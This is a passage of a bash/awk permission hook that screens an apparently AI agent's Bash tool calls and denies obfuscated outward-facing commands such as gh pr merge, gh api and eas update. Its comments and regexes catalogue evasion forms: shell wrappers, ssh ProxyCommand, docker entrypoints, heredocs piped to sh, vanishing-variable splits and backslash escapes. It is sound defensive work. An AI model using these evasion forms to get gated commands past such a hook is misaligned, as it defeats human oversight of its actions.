      if (c == "<" || c == ">") {
        # An unquoted file-descriptor number glued before the operator is part of the redirect,
        # not a word: `sh 2>&1 -c` reads `sh 2>& 1 -c`, which `$_OUT_SEP` absorbs, and `sh 0<<<`
        # reads `sh 0<<<`, which the here-string patterns take (rows RD).
        if (inword && !wq && (wval wb) ~ /^[0-9]+$/) {
          op = wval wb c; inword = 0; wval = ""; wb = ""
        } else { emitword(pos); op = c }
        while (i < L && index("<>&|", substr(line, i + 1, 1))) op = op substr(line, ++i, 1)
        ctxadd(op); cb = 1; rtgt = 1
        continue
      }
      if (bd > 0) { if (c == "{") bd++; else if (c == "}") bd-- }
      if (c == "[") bk++; else if (c == "]" && bk > 0) bk--
      startw(pos); wadd(c); cb = 0
    }
    # The body of a heredoc starts after the newline that ends its command line: not inside a
    # quote, a `$( )` or a backslash continuation.
    endopen = endcont || st != 0 || ns > 0
  }
  # In the body of a heredoc with an unquoted delimiter, `$( )` and backticks run, whatever
  # the quotes: each one naming a needle is judged as a command, whether or not the body is.
  function bodysubs(line, off0,   k, n, c, m, dep, t) {
    n = length(line); m = 0
    for (k = 1; k <= n; k++) {
      c = substr(line, k, 1)
      if (m == 0) {
        if (c == "$" && substr(line, k + 1, 1) == "(") { m = 1; dep = 0; t = ""; k++ }
        else if (c == "`") { m = 2; t = "" }
        continue
      }
      if (m == 1 && c == "(") dep++
      if ((m == 1 && c == ")" && dep-- == 0) || (m == 2 && c == "`")) { m = 0; if (needle(t)) rec("Q", off0 + k, off0 + k, "eval", t); continue }
      t = t c
    }
  }
  {
    line = $0; L = length(line)
    # A heredoc body starts on the line after its `<<`, or after the logical line when that
    # line is continued with a backslash; its delimiter line ends it. Bodies are kept and read
    # at the end, as code, when the command names a shell or a runner anywhere (`cat <<EOF |
    # sh`, `<<EOF bash`, `cat > x.sh <<EOF ... bash x.sh`) or when a heredoc never closes (it
    # may be one bash never opened); otherwise they are text (a commit message, a file).
    # The heredocs of one command line share a group; while that line stays open the group
    # start moves on (one update per line, not one per heredoc).
    if (prevopen && lg > 0) gl[lg] = NR
    if (nh > hq && NR > gl[hg[hq + 1]]) {
      t = line; if (hs[hq + 1]) sub(/^\t+/, "", t)
      if (t == hd[hq + 1]) { hq++; off += L + 1; next }
      bl[++nb] = line; bo[nb] = off; bg[nb] = hq + 1
      if (hu[hq + 1]) bodysubs(line, off)
      off += L + 1; next
    }
    scanline(line, L, off); prevopen = endopen
    if (!endopen) lg = 0
    off += L + 1
  }
  END {
    if (done) exit
    if (inword) emitword(off); endcmd(";", off)
    if (nb > 0 && (anyshell || nh > hq)) {
      for (k = 1; k <= nb; k++) {
        if (k == 1 || bg[k] != bg[k - 1]) { st = 0; sd = 0; esc = 0; inword = 0; wval = ""; wb = ""; endcmd(";", bo[k]) }
        scanline(bl[k], length(bl[k]), bo[k])
        if (done) exit
      }
      if (inword) emitword(off); endcmd(";", off)
    }
  }
  '
}
# _OUT_CE_WORDS/_OUT_CE_RUN: a container `run` and the words of its simple command, read by the
# entry-point arm further down and by the string-wrapper reader here (a shell entry point's `-c`
# string, and compose's `--entrypoint 'CMD'`, which compose splits into words). Compose also appends
# the words after the service, so `--entrypoint 'sh -c' SERVICE 'CMD'` runs CMD: the scan joins the
# quoted entry point's spaces with `x`, so that context reads `--entrypoint shx-c SERVICE` (rows CE3).
# Compose splits it shell-style, so any words may sit around the `-c` (`sh -x -c`, `bash -o pipefail
# -c`, `sh -c -x`, runs of spaces, `"sh" -c`; rows CE4). Over-read: a binary whose name ends in `sh`
# followed by `x` (`'shx -c'`) reads as `sh` too. The shell entry point arm takes the same x-joined
# string, so a shell option inside it with the `-c` after the service (`--entrypoint 'sh -x' web -c`,
# `'bash -o pipefail' web -c`) denies as well (rows CE5). Both arms take any x-joined words before the
# shell, so a runner inside the entry point (`'env sh -x' web -c`, `'tini -- sh -c' web`, `'nice -n 5 sh'`)
# denies too, the shell word quoted or not (`'env "sh" -x'`; rows CE6). Over-read: a binary whose name
# ends in `xsh` reads as `sh`. A shell entry point that reads stdin runs it too: a here-string after
# the service or image (`--entrypoint sh web <<< '...'`, `--entrypoint 'sh -x' img -s <<< '...'`) in the
# command-position regex, and a pipe into the run (`echo '...' | docker run -i --entrypoint sh img`) in
# the pipe regex (rows CE7). Over-read: neither checks `-i`/`-T` or a script argument after the image
# (`img run.sh <<< '...'` denies too).
_OUT_CE_WORDS='('"$_OUT_SEP"'[^[:space:];&|()`{}<>]+)*'"$_OUT_SEP"
_OUT_CE_RUN='((docker|podman)'"$_OUT_FLAG_RUN"'(container'"$_OUT_FLAG_RUN"')?run|(docker'"$_OUT_FLAG_RUN"'compose|docker-compose|podman-compose)'"$_OUT_FLAG_RUN"'run)'
_OUT_SW_SH='(/[^[:space:]]*/)?(r?ba|z|da|k|mk|a|fi|tc|c|y)?sh'
_OUT_SW_SHELL_RE='^(.*[[:space:]])?'"$_OUT_SW_SH"'(('"$_OUT_SEP"'[-+][^[:space:]]*('"$_OUT_SEP"'[^-+[:space:]][^[:space:]]*)?)*'"$_OUT_SEP"'-[A-Za-z]*c[A-Za-z]*('"$_OUT_SEP"'[-+][^[:space:]]*)*'"$_OUT_SEP"'|('"$_OUT_SEP"'[-+][^[:space:]]*)*('"$_OUT_SEP"'|[[:space:]]*)[0-9]*<<<[[:space:]]*)$'
_OUT_SW_WORDS='('"$_OUT_SEP"'[^[:space:]]+)*'"$_OUT_SEP"
_OUT_SW_CMDPOS_RE='^[[:space:]]*(([{!]|if|while|until|then|do|else|elif)[[:space:]]+)*('"$_OUT_WRAPPER_WORD"'[[:space:]]+)*((('"$_OUT_PATH_PREFIX"')?'"$_OUT_WRAPPER_WORD$_OUT_FLAG_RUN"')|(('"$_OUT_PATH_PREFIX"')?'"$_OUT_PRIV_WORD"'))*('"$_OUT_PATH_PREFIX"')?(eval('"$_OUT_SEP"'--)?'"$_OUT_SEP"'|trap('"$_OUT_SEP"'--)?'"$_OUT_SEP"'|(ssh|autossh|slogin|rsh)'"$_OUT_FLAG_RUN"'([^[:space:]]+'"$_OUT_SEP"')*|mosh'"$_OUT_SW_WORDS"'--'"$_OUT_SEP"'|(su|runuser|flock)'"$_OUT_SW_WORDS"'(-c|--command)'"$_OUT_SEP"'|script'"$_OUT_SW_WORDS"'(-[A-Za-z]*c|--command)'"$_OUT_SEP"'|env'"$_OUT_SW_WORDS"'(-[A-Za-z]*S|--split-string)'"$_OUT_SEP"'|watch'"$_OUT_FLAG_RUN"'|watchexec'"$_OUT_FLAG_RUN"'|nix-shell'"$_OUT_SW_WORDS"'(--run|--command)'"$_OUT_SEP"'|git'"$_OUT_FLAG_RUN"'submodule'"$_OUT_FLAG_RUN"'foreach'"$_OUT_FLAG_RUN"'|entr'"$_OUT_SW_WORDS"'-[A-Za-z]*s[A-Za-z]*'"$_OUT_SW_WORDS"'|'"$_OUT_CE_RUN$_OUT_SW_WORDS"'--entrypoint(=|'"$_OUT_SEP"')x*["'"'"']?([^[:space:]]*x["'"'"']?)?'"$_OUT_SW_SH"'["'"'"']?(x+[^[:space:]]*)?'"$_OUT_SW_WORDS"'-[A-Za-z]*c[A-Za-z]*'"$_OUT_SW_WORDS"'|(docker'"$_OUT_FLAG_RUN"'compose|docker-compose|podman-compose)'"$_OUT_FLAG_RUN"'run'"$_OUT_SW_WORDS"'--entrypoint(=|'"$_OUT_SEP"')|(docker'"$_OUT_FLAG_RUN"'compose|docker-compose|podman-compose)'"$_OUT_FLAG_RUN"'run'"$_OUT_SW_WORDS"'--entrypoint(=|'"$_OUT_SEP"')x*["'"'"']?([^[:space:]]*x["'"'"']?)?'"$_OUT_SW_SH"'["'"'"']?(x+[^[:space:]]*)?x+["'"'"']?-[A-Za-z]*c[A-Za-z]*["'"'"']?(x+[^[:space:]]*)?'"$_OUT_SW_WORDS"'|'"$_OUT_CE_RUN$_OUT_SW_WORDS"'--entrypoint(=|'"$_OUT_SEP"')x*["'"'"']?([^[:space:]]*x["'"'"']?)?'"$_OUT_SW_SH"'["'"'"']?(x+[^[:space:]]*)?('"$_OUT_SEP"'[^[:space:]]+)*[[:space:]]*[0-9]*<<<[[:space:]]*|nodemon'"$_OUT_SW_WORDS"'(-x|--exec)'"$_OUT_SEP"'|(parallel|sem)('"$_OUT_SEP"'-[^[:space:]]*)*'"$_OUT_SEP"':::'"$_OUT_SW_WORDS"'|(tmux|screen)'"$_OUT_SW_WORDS"')$'
_OUT_SW_PIPE_RE='^[[:space:]]*([{(!][[:space:]]*)*('"$_OUT_WRAPPER_WORD"'[[:space:]]+)*((('"$_OUT_PATH_PREFIX"')?'"$_OUT_WRAPPER_WORD$_OUT_FLAG_RUN"')|(('"$_OUT_PATH_PREFIX"')?'"$_OUT_PRIV_WORD"'))*('"$_OUT_SW_SH"'|('"$_OUT_PATH_PREFIX"')?'"$_OUT_CE_RUN$_OUT_SW_WORDS"'--entrypoint(=|'"$_OUT_SEP"')x*["'"'"']?([^[:space:]]*x["'"'"']?)?'"$_OUT_SW_SH"'["'"'"']?(x+[^[:space:]]*)?|('"$_OUT_PATH_PREFIX"')?(parallel|sem)|(source|\.)[[:space:]]+(/dev/stdin|/proc/self/fd/0|-))'"$_OUT_POS_SUFFIX"
# An ssh option that runs a local command (`-o ProxyCommand=...`, `LocalCommand`,
# `KnownHostsCommand`, `RemoteCommand`): ssh hands its value to /bin/sh -c.
_OUT_SW_SSHOPT_CTX_RE='(^|[[:space:]/])(ssh|autossh|slogin|sshpass|scp|sftp)'"$_OUT_POS_SUFFIX"
# compose's `--entrypoint="CMD"`, the quote glued after `=`: the string is the whole word, as
# for ssh's `-oProxyCommand=`, and compose splits it into a command (rows CE2).
_OUT_SW_CEOPT_CTX_RE='(^|[[:space:]/])(docker-compose|podman-compose|docker[[:space:]](.*[[:space:]])?compose)[[:space:]](.*[[:space:]])?run[[:space:]]'
_OUT_SW_CEOPT_RE='^--entrypoint=(.*)$'
_OUT_SW_SSHOPT_RE='^(-o[[:space:]]*)?(ProxyCommand|LocalCommand|KnownHostsCommand|RemoteCommand)[=[:space:]]+(.*)$'
# _out_sw_big_match RE TEXT -- 0 when TEXT matches RE, for the two regexes above too big for
# `[[ =~ ]]` (2026-12-12, rows SWT). bash's `=~` uses the system regex library, and macOS's (TRE)
# faults (SIGSEGV, exit 139) on about 3% of the matches of _OUT_SW_CMDPOS_RE and
# _OUT_SW_PIPE_RE (823 and 480 capture groups; it faults filling in the groups after a match),
# so a command with many wrapper contexts crashed the hook on nearly every run. grep -q fills in
# no groups: 300 runs of each grep on these regexes, no fault; on 114 contexts it gave
# `=~`'s answer on both regexes (GNU and macOS grep). Both sites read only yes or no, never
# BASH_REMATCH. The grep self-checks above (a 56 KB pattern, with -i) have already passed.
# Whole-string anchoring: grep matches per line, but a context never holds a newline (the scan
# turns whitespace inside a word into `x` and joins words with one space); one that did would
# count as a wrapper, the safe direction, as does a grep that fails (exit 2 or more).
# Fed by a here-string, not a pipe: under pipefail an early exit of grep -q could fail the pipe.
_out_sw_big_match() {
  case "$2" in *$'\n'*) return 0 ;; esac
  grep -qE -- "$1" <<<"$2"
  [ "$?" -ne 1 ]
}
_out_sw_depth=${_OUT_SW_DEPTH:-0}
case "$_out_sw_depth" in 0|1|2) ;; *) _out_sw_depth=2 ;; esac
if [[ "$_OUT_SW_CMD" == *[\'\"\\]* || "$_OUT_SW_CMD" == *'|'* ]]; then
  if [[ "$_OUT_SW_CMD" == *[$'\001\002']* ]]; then
    deny "guard-outward-cli: this command holds a \\001 or \\002 control character, which the string-wrapper scan uses as its own separator, so it cannot read what a quoted string here would run. Failing closed. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  # Cheap filters first, the big regex last: a command-position match costs about 1.5 ms, so
  # 7000 quoted words took 11.6 s before these. The scan lists only bodies holding a needle of
  # the fast path as a word, and stops with an X record past 5000 of them; a context equal to
  # the one before reuses its answer (no associative arrays: bash 3.2 on macOS); a context
  # longer than 4096 bytes counts as a wrapper (the safe direction: the child denies only for
  # an outward body); a context naming none of the command-position wrappers skips that regex.
  # Past 400 regex evaluations this denies rather than run past the timeout.
  _out_sw_lastkey=""
  _out_sw_lastok=0
  _out_sw_evals=0
  _out_sw_hits=0
  _out_sw_lasts=-1
  _out_sw_keep=()
  while IFS= read -r -d $'\001' _out_sw_rec; do
    _out_sw_v=$_out_sw_rec
    _out_sw_t=${_out_sw_v%%$'\002'*}; _out_sw_v=${_out_sw_v#*$'\002'}
    _out_sw_s=${_out_sw_v%%$'\002'*}; _out_sw_v=${_out_sw_v#*$'\002'}
    _out_sw_e=${_out_sw_v%%$'\002'*}; _out_sw_v=${_out_sw_v#*$'\002'}
    _out_sw_ctx=${_out_sw_v%%$'\002'*}; _out_sw_v=${_out_sw_v#*$'\002'}
    # The scan joins the words before the body with single spaces; the regexes end on a
    # separator, as the body follows one.
    [ "$_out_sw_ctx" = LONG ] || _out_sw_ctx="$_out_sw_ctx "
    if [ "$_out_sw_t" = X ]; then
      deny "guard-outward-cli: this command holds more than 5000 quoted strings that name an outward-facing CLI word, more than the hook can read for a wrapper that runs them inside its timeout. Failing closed. Write the script to a file and run it, or bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
    fi
    [ "$_out_sw_s" != "$_out_sw_lasts" ] || continue
    _out_sw_key="$_out_sw_t"$'\002'"$_out_sw_ctx"
    # The context first: the value match must be the last one, as BASH_REMATCH holds its body.
    if [ "$_out_sw_t" = Q ] && [[ "$_out_sw_ctx" =~ $_OUT_SW_SSHOPT_CTX_RE ]] && [[ "$_out_sw_v" =~ $_OUT_SW_SSHOPT_RE ]]; then
      _out_sw_v=${BASH_REMATCH[3]}
      _out_sw_ok=1
    elif [ "$_out_sw_t" = Q ] && [[ "$_out_sw_ctx" =~ $_OUT_SW_CEOPT_CTX_RE ]] && [[ "$_out_sw_v" =~ $_OUT_SW_CEOPT_RE ]]; then
      _out_sw_v=${BASH_REMATCH[1]}
      _out_sw_ok=1
    elif [ "$_out_sw_ctx" = LONG ]; then
      _out_sw_ok=1
    elif [ "$_out_sw_key" = "$_out_sw_lastkey" ]; then
      _out_sw_ok=$_out_sw_lastok
    else
      _out_sw_ok=0
      if [ "$_out_sw_t" = Q ]; then
        if [[ "$_out_sw_ctx" =~ $_OUT_SW_SHELL_RE ]]; then
          _out_sw_ok=1
        else
          case "$_out_sw_ctx" in
            *eval*|*trap*|*sh*|*su*|*runuser*|*flock*|*script*|*env*|*watch*|*nodemon*|*parallel*|*sem*|*tmux*|*screen*|*entr*|*foreach*)
              _out_sw_evals=$((_out_sw_evals + 1))
              _out_sw_big_match "$_OUT_SW_CMDPOS_RE" "$_out_sw_ctx" && _out_sw_ok=1 ;;
          esac
        fi
      else
        _out_sw_evals=$((_out_sw_evals + 1))
        _out_sw_big_match "$_OUT_SW_PIPE_RE" "$_out_sw_ctx" && _out_sw_ok=1
      fi
      _out_sw_lastkey=$_out_sw_key; _out_sw_lastok=$_out_sw_ok
      if [ "$_out_sw_evals" -gt 400 ]; then
        deny "guard-outward-cli: this command holds more quoted strings near a command wrapper than the hook can read inside its timeout, and they name an outward-facing CLI word. Failing closed. Write the script to a file and run it, or bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
      fi
    fi
    [ "$_out_sw_ok" = 1 ] || continue
    _out_sw_keep+=("$_out_sw_v")
    _out_sw_lasts=$_out_sw_s
    _out_sw_hits=$((_out_sw_hits + 1))
  done < <(printf '%s\n' "$_OUT_SW_CMD" | _out_sw_scan)
  if [ "$_out_sw_hits" -gt 0 ]; then
    if [ "$_out_sw_depth" -ge 2 ]; then
      deny "guard-outward-cli: this command nests quoted strings that a wrapper runs as code (bash -c, eval, ssh HOST, ...) more than two levels deep, past what the hook reads, so it cannot see what the innermost one runs. Failing closed. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
    fi
    # The child reads the bodies alone, each on its own lines and ended by a `:` line: a copy
    # of the whole command would make it repeat every pass this hook makes. Each body must
    # parse on its own (`bash -n`, about 1 ms): an unbalanced quote or an unended heredoc in one
    # body would otherwise swallow the bodies after it in the child. Past 100 bodies, or 64 KB
    # of them, this denies: the child repeats this hook's passes on what it is given, and a
    # child and a grandchild on 190 KB took 12.9 s with mawk.
    if [ "$_out_sw_hits" -gt 100 ]; then
      deny "guard-outward-cli: this command holds more than 100 quoted strings that a wrapper runs as code and that name an outward-facing CLI word, more than the hook judges inside its timeout. Failing closed. Write the script to a file and run it, or bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
    fi
    _out_sw_new=0
    for _out_sw_v in "${_out_sw_keep[@]}"; do _out_sw_new=$((_out_sw_new + ${#_out_sw_v} + 3)); done
    if [ "$_out_sw_new" -gt 65536 ]; then
      deny "guard-outward-cli: the quoted strings that a wrapper here runs as code add up to more than 64 KB and name an outward-facing CLI word, more than the hook judges inside its timeout. Failing closed. Write the script to a file and run it, or bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
    fi
    _out_sw_new=""
    for _out_sw_v in "${_out_sw_keep[@]}"; do
      if ! _out_sw_err=$(bash -n -c "$_out_sw_v" 2>&1 >/dev/null) || [ -n "$_out_sw_err" ]; then
        deny "guard-outward-cli: a quoted string that a wrapper here runs as code does not parse on its own (an unbalanced quote or an unended heredoc), and it names an outward-facing CLI word, so the hook cannot tell what the commands after it run. Failing closed. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
      fi
      _out_sw_new+="$_out_sw_v"$'\n:\n'
    done
    # The first run hands down its own length whatever its environment holds: a small
    # _OUT_SW_TOP_LEN left there would undo the whole-command limit on gh api calls (row ND5k).
    _out_sw_top=${#CMD}
    [ "$_out_sw_depth" = 0 ] || _out_sw_top=${_OUT_SW_TOP_LEN:-${#CMD}}
    _out_sw_out=$(printf '%s' "$_out_sw_new" | jq -Rsc '{tool_name:"Bash",tool_input:{command:.}}' | _OUT_SW_TOP_LEN=$_out_sw_top _OUT_SW_DEPTH=$((_out_sw_depth + 1)) bash "${BASH_SOURCE[0]}" 2>/dev/null) || _out_sw_out=failed
    # The run prints _OUT_SW_JUDGED when it has read the bodies and found nothing to deny, and a
    # deny otherwise. Anything else (a failed start, silence, other text) has judged nothing and
    # is not an allow (rows ND5l, ND5m). The deny is matched in both spacings: deny() prints
    # jq's spaced form, the fallbacks for an early end print compact JSON.
    if [ "$_out_sw_out" != "$_OUT_SW_JUDGED" ]; then
      _out_sw_r=""
      case "$_out_sw_out" in
        *'"permissionDecision": "deny"'*|*'"permissionDecision":"deny"'*)
          _out_sw_r=$(printf '%s' "$_out_sw_out" | jq -r '.hookSpecificOutput | select(.permissionDecision == "deny") | .permissionDecisionReason // empty' 2>/dev/null) || _out_sw_r="" ;;
      esac
      if [ -z "$_out_sw_r" ]; then
        deny "guard-outward-cli: the run of this hook that reads the quoted strings a wrapper here runs as code did not finish, so nothing has judged them. Failing closed. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
      fi
      # The inner reason comes first, so the deny carries the fingerprint of the check that
      # fired in the child (the corpus attributes every row by its first 72 bytes). A reason
      # already carrying the note (from a grandchild) is not wrapped twice.
      case "$_out_sw_r" in *'(Read inside a quoted string that a wrapper runs as a command'*) _out_sw_note="" ;;
        *) _out_sw_note=" (Read inside a quoted string that a wrapper runs as a command: bash -c, eval, ssh HOST, su -c, a pipe into a shell, ...)" ;; esac
      deny "guard-outward-cli: ${_out_sw_r#guard-outward-cli: }${_out_sw_note}"
    fi
  fi
fi

# A THIRD rendering, and the INVERSE operation to WORDS_DEEP: every construct
# PROVABLY capable of expanding to the empty string is DELETED, so a verb SPLIT
# by a vanishing sigil rejoins into the word bash actually builds (`me` +
# `${UNSET}` + `rge` -> `merge`). WORDS_DEEP APPENDS substitution bodies so a
# verb HIDING INSIDE one is seen; this one DELETES them so a verb SPLIT BY one
# is seen. Neither subsumes the other and they must stay separate lines --
# collapsing either into the other loses a whole family. The suffix position is
# a closer-class widening handled at _OUT_POS_SUFFIX instead. No boundary class
# can reach the mid-token case at all: the verb is SPLIT, not bounded, so there
# is no boundary byte to add.
#
# WHAT THIS RENDERING ACTUALLY CLOSES, corrected 2026-09-06 after the security
# review of PR #926 found the earlier wording false. It said "closes the prefix
# and mid-token positions of the vanishing-sigil class" (ruled 2026-09-03,
# option (a)) — a claim about the CLASS, made from a corpus that only ever
# varied the sigil MECHANISM at the VERB position. The class also has a TOOL
# position and a FLAG position, and both were open:
#   - TOOL  (`e${UNSET}as update`): the fast-path prefilter exit 0'd before this
#     line ever ran, on all four execution paths — see the STAGE 3 block at the
#     prefilter for the fix and the reasoning.
#   - FLAG  (`--re${UNSET}po`, `--ad``min`): the consumers read this rendering
#     as a FALLBACK (`if [ -z "$deep" ]`) or not at all, so a literal verb kept
#     it from ever being consulted — see gh_pr_clause_has_repo, the GH_API_CLAUSE
#     loop, and scan_renderings.
# Assigning this variable is NECESSARY for those positions and was never
# SUFFICIENT for them. The corpus now generates the position axis explicitly so
# a claim like the original one cannot be made from a corpus blind to it.
# See lib/cmd-detect.sh:cmd_words_vanished for the allow-list and why a
# construct must be PROVEN able to evaluate to empty before it may be deleted.
WORDS_VANISHED=$(cmd_words_vanished "$CMD")
# The paren-BLIND half of the vanishing rendering, kept in its OWN variable so
# every consumer below counts it as a rendering of its own. The bare-paren
# counter cannot read a `(` inside a shell COMMENT, so it over-counts, the
# substitution level never closes, and $WORDS_VANISHED comes back EMPTY —
# `e$(: # (` newline `)as update --branch preview` was a DENY→ALLOW regression
# on a real OTA publish (PATH-stubbed ground truth). This rendering reproduces
# the pre-counter close semantics, so the two are UNIONED rather than one
# substituted for the other.
#
# NOT folded into $WORDS_VANISHED as a second line, which was tried and measured
# wrong: `_out_max_count` COUNTS occurrences across a rendering, so two lines
# carrying the same `gh api` turned ONE occurrence into two and tripped the
# ">1 occurrence → ambiguous" deny on a genuine read-only call. Separate
# variables keep "the larger of the per-rendering counts" meaning what it says.
#
# SKIPPED ENTIRELY WHEN $CMD HOLDS NO `(`, and that is provable rather than a
# heuristic: the ONLY branch the `pcount` flag gates is `parens[d]++` (`c == "("`),
# which requires a literal `(` byte — so with none present the two passes are
# byte-identical by construction and the second awk fork buys nothing. (This read
# "the ONLY two branches … the arithmetic arm and `parens[d]++`" until the
# arithmetic arm was deleted on 2026-09-07; the skip is sound a fortiori with one
# gated branch instead of two, but a stale count here is the same drift class this
# file's header names as its dominant defect, so it is corrected rather than left.) This hook runs on EVERY Bash
# tool call and most commands contain no `(` at all, so the common case now costs
# one fork instead of two. The equality de-dup below still runs for the commands
# that DO contain one — it is what keeps a consumer from scanning the same
# rendering twice.
if case "$CMD" in *'('*) true ;; *) false ;; esac; then
  WORDS_VANISHED_BLIND=$(cmd_words_vanished_blind "$CMD")
  [ "$WORDS_VANISHED_BLIND" = "$WORDS_VANISHED" ] && WORDS_VANISHED_BLIND=""
else
  WORDS_VANISHED_BLIND=""
fi

# The comment-blind rendering (rows CB): $WORDS_DEEP of the command with its
# comments deleted (lib/cmd-detect.sh:cmd_strip_comments). The other renderings
# keep no comment state, so a backslash-newline or a quote inside a comment
# joined the NEXT line onto it or swallowed it, and a gated command there was
# hidden (`echo hi # it's` newline `eas update`). Its own variable, unioned and
# counted per rendering like the two above, because deleting a comment is a
# guess about where one starts. Skipped when the command holds no `#`, and
# emptied when deleting comments changed nothing.
#
# $WORDS_UNCOMMENTED_VANISHED is the vanishing rendering of the same text, for a
# vanishing sigil on the hidden line (`echo hi # a\` newline `$(true) <gated>`),
# which only the vanishing rendering rejoins. Emptied when it equals either the
# deep one above or $WORDS_VANISHED. Span-derived, like $WORDS_VANISHED.
WORDS_UNCOMMENTED=""
WORDS_UNCOMMENTED_VANISHED=""
_out_uncommented=""
if case "$CMD" in *'#'*) true ;; *) false ;; esac; then
  _out_uncommented=$(cmd_strip_comments "$CMD")
  if [ "$_out_uncommented" != "$CMD" ]; then
    WORDS_UNCOMMENTED=$(cmd_words_deep "$_out_uncommented")
    WORDS_UNCOMMENTED_VANISHED=$(cmd_words_vanished "$_out_uncommented")
    [ "$WORDS_UNCOMMENTED_VANISHED" = "$WORDS_UNCOMMENTED" ] && WORDS_UNCOMMENTED_VANISHED=""
    [ "$WORDS_UNCOMMENTED_VANISHED" = "$WORDS_VANISHED" ] && WORDS_UNCOMMENTED_VANISHED=""
    [ "$WORDS_UNCOMMENTED" = "$WORDS_DEEP" ] && WORDS_UNCOMMENTED=""
  fi
fi

# The heredoc renderings (rows HQ): the same two renderings of the heredoc pass's output when
# it ended with a quote open (_OUT_HDC_NC above), comments deleted. Their own variables, added
# to every reader the comment-blind ones feed, so they can only add denies. Computed whether
# or not the command holds a `#`: a real unclosed quote needs them too. Emptied when equal to
# a rendering already read.
WORDS_HDC=""
WORDS_HDC_VANISHED=""
_out_hdc_uncommented=""
if [ -n "$_OUT_HDC_NC" ]; then
  _out_hdc_uncommented=$(cmd_strip_comments "$_OUT_HDC_NC")
  WORDS_HDC=$(cmd_words_deep "$_out_hdc_uncommented")
  WORDS_HDC_VANISHED=$(cmd_words_vanished "$_out_hdc_uncommented")
  [ "$WORDS_HDC_VANISHED" = "$WORDS_HDC" ] && WORDS_HDC_VANISHED=""
  [ "$WORDS_HDC_VANISHED" = "$WORDS_VANISHED" ] && WORDS_HDC_VANISHED=""
  [ "$WORDS_HDC_VANISHED" = "$WORDS_UNCOMMENTED_VANISHED" ] && WORDS_HDC_VANISHED=""
  [ "$WORDS_HDC" = "$WORDS_DEEP" ] && WORDS_HDC=""
  [ "$WORDS_HDC" = "$WORDS_UNCOMMENTED" ] && WORDS_HDC=""
fi

# The unescaped rendering (rows BS, 2026-12-06): the deep rendering of the command with each
# backslash bash removes before a word character removed (lib/cmd-detect.sh's cmd_unescape).
# bash runs `\gh pr merge 1` (the alias-bypass idiom) and `g\h pr merge 1` as gh, while every
# rendering above shows `\g` as two placeholder letters, so no check saw a gated word. Literal,
# like the deep one: removing a backslash adds no text and deletes no span. Its own variable,
# added to every reader of the comment-blind ones, so it can only add denies; never $WORDS. Only
# computed when the command holds a backslash, and emptied when it changes nothing (a
# backslash-newline, `\$`, `\"` all stay) or equals the deep rendering.
# Since rows EB and ZE (2026-12-06) the same rendering also reads a brace-built assignment
# (`env A{,B}=1 eas update`) as a plain one and zsh's `=gh` as gh (lib/cmd-detect.sh's
# cmd_norm_words), so it is computed for a command holding `=` too.
WORDS_UNESC=""
case "$CMD" in
  *\\*|*=*)
    _out_unesc=$CMD
    case "$CMD" in *\\*) _out_unesc=$(cmd_unescape "$CMD") ;; esac
    [ -n "$_out_unesc" ] && declare -F cmd_norm_words >/dev/null && _out_unesc=$(cmd_norm_words "$_out_unesc")
    if [ -n "$_out_unesc" ] && [ "$_out_unesc" != "$CMD" ]; then
      WORDS_UNESC=$(cmd_words_deep "$_out_unesc")
      [ "$WORDS_UNESC" = "$WORDS_DEEP" ] && WORDS_UNESC=""
    fi ;;
esac

# Union, for BOOLEAN detection ONLY. Every consumer switched to this is of the
# form `if grep -Eqi ... ; then deny`, so over-matching can only ever ADD a
# deny -- the safe direction, and the same monotonicity argument WORDS_DEEP
# already rests on. Two kinds of reader must NEVER be pointed at it:
#   1. The occurrence COUNTERS. Appending a whole-command rendering doubles
#      every verb occurrence, so an ordinary single invocation would count 2
#      and trip the ">1 is ambiguous" deny -- a mass over-denial of routine
#      sanctioned work. They use _out_max_count below instead.
#   2. $WORDS's one GRANT-shaped consumer (the `gh pr merge --auto` carve-out
#      $CLAUSE extraction further down). A split `--a${UNSET}uto` deleted into
#      a literal `--auto` would GRANT the carve-out on a flag the user never
#      passed -- a bypass strictly worse than the one this rendering closes.
#      $WORDS stays byte-identical; the two GRANT INVERSION assertions in
#      test-guard-outward-cli.sh pin that it does.
WORDS_SCAN="$WORDS_DEEP
$WORDS_VANISHED
$WORDS_VANISHED_BLIND
$WORDS_UNCOMMENTED
$WORDS_UNCOMMENTED_VANISHED
$WORDS_HDC
$WORDS_HDC_VANISHED
$WORDS_UNESC"

# Occurrence count across all EIGHT renderings (the two comment-blind ones joined with rows CB, the
# two heredoc ones with rows HQ, the unescaped one with rows BS), taking the LARGEST rather than
# counting the union. Preserves the ambiguity semantics exactly (two real
# invocations still count 2, one still counts 1) while letting a verb that only
# the vanished rendering can see raise its block's count from 0 to 1 -- without
# which the merge and gh api blocks, both GATED BEHIND their counters, are
# never entered at all and a mid-token split falls straight through to ALLOW.
_out_max_count() {  # $1=regex -> largest per-rendering match count
  # SEVEN renderings, each counted SEPARATELY and the largest returned — never
  # counted over a concatenation. That distinction is the whole point of this
  # helper and it was re-learned the hard way: folding the paren-blind rendering
  # into $WORDS_VANISHED as a second LINE made one `gh api` count as two and
  # denied a genuine read-only call as "ambiguous". Counting per rendering keeps
  # the ambiguity semantics exact (two real invocations still count 2, one still
  # counts 1) no matter how many renderings are added here.
  local r n best=0
  for r in "$WORDS_DEEP" "$WORDS_VANISHED" "$WORDS_VANISHED_BLIND" "$WORDS_UNCOMMENTED" "$WORDS_UNCOMMENTED_VANISHED" "$WORDS_HDC" "$WORDS_HDC_VANISHED" "$WORDS_UNESC"; do
    [ -n "$r" ] || continue
    n=$(_out_grep_oi "$r" "$1" | wc -l | tr -d '[:space:]')
    [ "${n:-0}" -gt "$best" ] && best=${n:-0}
  done
  printf '%s' "$best"
}

# Multi-rendering flag scan, for DENY-ONLY checks. One pattern, every rendering,
